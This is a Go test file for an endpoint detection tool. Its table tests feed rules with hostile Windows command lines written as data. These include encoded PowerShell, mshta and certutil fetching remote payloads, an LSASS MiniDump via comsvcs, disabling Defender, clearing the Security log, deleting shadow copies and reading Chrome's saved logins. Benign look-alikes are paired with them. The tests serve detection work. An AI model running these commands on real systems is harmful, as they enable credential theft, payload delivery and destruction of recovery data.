// ─────────────────────────────────────────────────────────────────────────────
//  Palamedes (codename OSIA) · Intent-Behaviour Divergence for the endpoint
//
//  File:         internal/detect/detect_test.go
//  Description:  Table tests for the ATT&CK-mapped detection rules, including
//                benign look-alikes that must not match.
//  Author:       Rayyan Umair
//  Copyright:    © 2026 Rayyan Umair. All rights reserved.
// ─────────────────────────────────────────────────────────────────────────────

package detect

import (
	"testing"
	"time"

	"palamedes/internal/event"
)

const sys32 = `C:\Windows\System32\`

func proc(image, parent, cmd string) event.Event {
	return event.Event{Time: time.Now(), Kind: event.ProcessStart, Source: "t", Key: "k", ParentKey: "p",
		Image: image, ParentImage: parent, CommandLine: cmd}
}

func TestRules(t *testing.T) {
	cases := []struct {
		name string
		ev   event.Event
		want string // rule id, or "" for no match
	}{
		{"encoded powershell", proc(sys32+"WindowsPowerShell\\v1.0\\powershell.exe", sys32+"cmd.exe", "powershell -enc SQBFAFgAIAAoAE4AZQB3AC0A"), "PAL-D001"},
		{"plain powershell", proc(sys32+"WindowsPowerShell\\v1.0\\powershell.exe", sys32+"cmd.exe", "powershell -NoLogo"), ""},
		{"word starts cmd", proc(sys32+"cmd.exe", `C:\Office\WINWORD.EXE`, "cmd /c whoami"), "PAL-D002"},
		{"mshta remote", proc(sys32+"mshta.exe", `C:\Windows\explorer.exe`, "mshta http://203.0.113.1/a.hta"), "PAL-D003"},
		{"certutil download", proc(sys32+"certutil.exe", sys32+"cmd.exe", "certutil -urlcache -split -f http://x/a a.exe"), "PAL-D004"},
		{"certutil hash (benign)", proc(sys32+"certutil.exe", sys32+"cmd.exe", "certutil -hashfile a.iso SHA256"), ""},
		{"comsvcs minidump", proc(sys32+"rundll32.exe", sys32+"cmd.exe", "rundll32 comsvcs.dll, MiniDump 652 l.dmp full"), "PAL-D005"},
		{"schtasks create", proc(sys32+"schtasks.exe", sys32+"cmd.exe", "schtasks /create /tn x /tr y"), "PAL-D008"},
		{"schtasks query (benign)", proc(sys32+"schtasks.exe", sys32+"cmd.exe", "schtasks /query"), ""},
		{"defender off", proc(sys32+"WindowsPowerShell\\v1.0\\powershell.exe", "x.exe", "Set-MpPreference -DisableRealtimeMonitoring $true"), "PAL-D009"},
		{"clear log", proc(sys32+"wevtutil.exe", sys32+"cmd.exe", "wevtutil cl Security"), "PAL-D010"},
		{"query log (benign)", proc(sys32+"wevtutil.exe", sys32+"cmd.exe", "wevtutil qe Security"), ""},
		{"shadow delete", proc(sys32+"vssadmin.exe", sys32+"cmd.exe", "vssadmin delete shadows /all /quiet"), "PAL-D014"},
		{"lsass open", event.Event{Time: time.Now(), Kind: event.ProcessOpen, Source: "t", Image: `C:\Temp\x.exe`, TargetImage: sys32 + "lsass.exe", Access: "0x1FFFFF"}, "PAL-D005"},
		{"defender reads lsass (benign)", event.Event{Time: time.Now(), Kind: event.ProcessOpen, Source: "t", Image: `C:\ProgramData\Microsoft\Windows Defender\MsMpEng.exe`, TargetImage: sys32 + "lsass.exe"}, ""},
		{"login data read", event.Event{Time: time.Now(), Kind: event.FileRead, Source: "t", Image: `C:\x\upd.exe`, Path: `C:\Users\u\AppData\Local\Google\Chrome\User Data\Default\Login Data`}, "PAL-D006"},
		{"run key", event.Event{Time: time.Now(), Kind: event.Registry, Source: "t", Image: `C:\Temp\w.exe`, Path: `HKU\S\Software\Microsoft\Windows\CurrentVersion\Run\w`}, "PAL-D007"},
		{"script host beacon", event.Event{Time: time.Now(), Kind: event.Network, Source: "t", Image: sys32 + "mshta.exe", DestIP: "203.0.113.1", DestPort: 80}, "PAL-D013"},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			got := New().Evaluate(c.ev)
			if c.want == "" {
				if len(got) != 0 {
					t.Fatalf("benign event matched %s", got[0].Rule)
				}
				return
			}
			for _, d := range got {
				if d.Rule == c.want {
					return
				}
			}
			t.Fatalf("want %s, got %+v", c.want, got)
		})
	}
}

func TestDiscoveryBurst(t *testing.T) {
	d := New()
	t0 := time.Now()
	var hits int
	for i, tool := range []string{"whoami.exe", "ipconfig.exe", "systeminfo.exe"} {
		e := proc(sys32+tool, sys32+"cmd.exe", tool)
		e.Time = t0.Add(time.Duration(i) * 10 * time.Second)
		for _, x := range d.Evaluate(e) {
			if x.Rule == "PAL-D011" {
				hits++
			}
		}
	}
	if hits != 1 {
		t.Fatalf("want the burst rule on the third tool only, got %d hits", hits)
	}
	late := proc(sys32+"netstat.exe", sys32+"cmd.exe", "netstat")
	late.Time = t0.Add(10 * time.Minute)
	for _, x := range d.Evaluate(late) {
		if x.Rule == "PAL-D011" {
			t.Fatal("tools outside the window must not count towards a burst")
		}
	}
}
